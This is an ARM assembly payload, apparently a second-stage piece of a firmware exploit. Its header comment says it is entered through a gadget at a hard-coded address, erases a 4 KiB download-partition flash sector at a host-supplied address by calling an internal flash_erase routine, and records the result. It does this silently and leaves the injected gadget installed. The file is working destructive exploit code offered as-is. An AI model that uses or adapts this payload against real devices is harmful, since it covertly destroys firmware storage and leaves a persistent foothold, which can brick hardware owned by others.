.syntax unified
.arm
.global _start

/* Erase one 4 KiB download-partition sector (v2). Entered via gadget
 * 0x2F8A7 with r3 = value pointer. The host appends a u32 sector
 * address. Calls flash_erase(addr, 4096) at 0xCCA6D and stores the
 * return code at 0x405E14. Silent; the gadget stays installed.
 */
_start:
    push    {r4, r5, lr}
    add     r4, r3, #(hdr - _start)
    ldr     r0, [r4]                 /* sector address                 */
    mov     r1, #0x1000              /* 4 KiB                          */
    ldr     r5, =0x000cca6d
    blx     r5                       /* flash_erase(addr, 4096)        */
    ldr     r4, =0x00405e14
    str     r0, [r4]                 /* marker[4:8] = return code      */
    pop     {r4, r5, pc}
    .ltorg
hdr:
    /* Host appends: u32 sector address. */
